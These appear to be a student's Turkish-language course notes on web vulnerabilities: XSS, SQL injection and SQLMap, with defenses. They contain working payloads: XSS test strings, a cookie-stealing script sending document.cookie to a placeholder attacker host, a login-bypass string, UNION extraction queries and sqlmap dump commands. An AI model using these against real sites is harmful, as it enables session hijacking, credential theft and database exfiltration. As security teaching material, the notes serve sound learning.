# Hafta 6 — Web Uygulama Açıkları: XSS · SQL Injection · SQLMap

Bu hafta istemci tarafında kod çalıştırma (XSS) ve veritabanını kandırma (SQL Injection) konularını işledim. Notlar kavramın yanında **kullanılan payload'ları ve adım adım uygulamayı** da içeriyor. (Gerçek hedef/flag/parola yerine `HEDEF` ve örnek değerler var.)

---

## 1. XSS (Cross-Site Scripting)

### Kavram
Uygulama, kullanıcı girdisini **çıktıda kodlamadan** yazdırıyorsa saldırgan sayfaya kendi JavaScript'ini sokar. Kod **kurbanın tarayıcısında** çalışır → çerez/oturum çalma, sahte form, yönlendirme. Kök sebep: girdinin HTML/JS bağlamında doğrulanmadan basılması.

### Türler
- **Reflected (yansıyan):** payload istekle gelir, yanıtta hemen geri yansır (arama kutusu, URL parametresi). Kurbana link ile ulaştırılır.
- **Stored (kalıcı):** payload sunucuda saklanır (yorum, profil) → sayfayı açan herkeste çalışır. En tehlikelisi.
- **DOM-based:** zafiyet tamamen istemci JS'inde (`innerHTML`, `location.hash`); sunucuya hiç gitmeyebilir.
- **Blind XSS:** çıktının saldırgana görünmediği (admin paneli, log) stored XSS; OOB çağrıyla doğrulanır.
- **HTML Injection:** JavaScript'siz, yalnız HTML enjekte etme — XSS'in hafif akrabası.

### Tespit/sömürü — payload'lar
Önce `'` `"` `<` `>` karakterlerinin yanıtta nasıl çıktığına bakılır, sonra:
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><svg onload=alert(1)>
<body onload=alert(document.domain)>
```
Oturum/çerez çalma (kavramsal — **Session Hijacking**):
```html
<script>new Image().src="http://SALDIRGAN/c?="+document.cookie</script>
```
`HttpOnly` çerezler `document.cookie` ile okunamaz → bu saldırı engellenir.

### Korunma
Bağlama göre **çıktı kodlama** (HTML/attribute/JS) · **CSP** (Content-Security-Policy) · girdi doğrulama · `innerHTML` yerine `textContent` · çerezlere `HttpOnly`/`Secure`.
**Araçlar:** `XSStrike` · `Dalfox`.

---

## 2. SQL Injection

### Kavram
Kullanıcı girdisi SQL sorgusuna **string olarak** eklenirse saldırgan sorgunun mantığını değiştirir → kimlik doğrulama atlatma, veri sızdırma, tüm veritabanını çekme.

### Login bypass
```sql
' OR '1'='1' -- 
```
Koşul her zaman doğru döner, giriş açılır; `-- ` (boşlukla) / `#` / `/* */` kalanı yorum yapar.

### Türler
- **In-band / UNION-based:** sonuç doğrudan sayfada; `UNION SELECT` ile veri çekme.
- **Error-based:** veritabanı hata mesajından veri sızdırma.
- **Blind - Boolean:** sayfa doğru/yanlışa göre değişir (`AND 1=1` vs `AND 1=2`).
- **Blind - Time-based:** çıktı yok; `SLEEP(5)` ile yanıt gecikmesinden anlama.

### UNION saldırısı — adımlar
```sql
-- 1) Kolon sayısını bul
' ORDER BY 1--     ' ORDER BY 2--   ...   (hata verene kadar artır)
' UNION SELECT NULL--     ' UNION SELECT NULL,NULL--
-- 2) Veritabanı / sürüm
' UNION SELECT database(),version()--
-- 3) Tabloları listele
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()--
-- 4) Kolonları listele
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
-- 5) Veriyi çek
' UNION SELECT username,password FROM users--
```
`information_schema` = veritabanının kendi kataloğu (tüm tablo/kolon listesi).

### Korunma
**Prepared statements / parametreli sorgular** (en etkili; veri koddan ayrılır) · ORM · girdi doğrulama · en az yetkili DB kullanıcısı · hata mesajlarını gizleme.

---

## 3. SQLMap (otomasyon)

Manuel SQLi'yi otomatikleştiren araç — ama ne yaptığını anlamak için önce manuel SQLi şart.
```bash
# Zafiyet var mı + veritabanlarını listele
sqlmap -u "https://HEDEF/page.php?id=1" --dbs --batch
# Bir veritabanının tabloları
sqlmap -u "https://HEDEF/page.php?id=1" -D dbadi --tables
# Bir tablonun kolonları
sqlmap -u "https://HEDEF/page.php?id=1" -D dbadi -T users --columns
# Veriyi çek
sqlmap -u "https://HEDEF/page.php?id=1" -D dbadi -T users -C username,password --dump
```
- `--batch` → etkileşimsiz (varsayılan cevaplar). POST için `--data`, oturum arkası için `--cookie`.
- Tespit mantığı: `AND 1=1` (doğru) vs `AND 1=2` (yanlış) yanıt farkı. `--level`/`--risk` derinliği artırır.

---

## Önemli Çıkarımlar
- XSS **istemcide** (kurbanın tarayıcısı), SQLi **sunucuda** (veritabanı) çalışır — ikisi de aynı hatadan: **girdiyi koddan ayırmamak**.
- XSS çözümü **çıktı kodlama + CSP**, SQLi çözümü **prepared statements**. Filtre/blacklist güvenilir değil.
- Stored XSS, reflected'den tehlikeli (herkeste çalışır). Blind sürümler çıktı görünmese de vardır.
- `' OR '1'='1` klasik login bypass; `information_schema` veritabanının haritası.
- SQLMap güçlü ama manuel temel olmadan ne bulduğunu yorumlayamazsın.

> *Not: Sınav cevapları, parolalar ve flag'ler gizlilik için burada paylaşılmaz — yalnızca kavramlar, komutlar ve yöntemler anlatılır.*

## Durum
Hafta 6 tamamlandı — XSS, SQL Injection, Basic SQLi lab ve SQLMap.
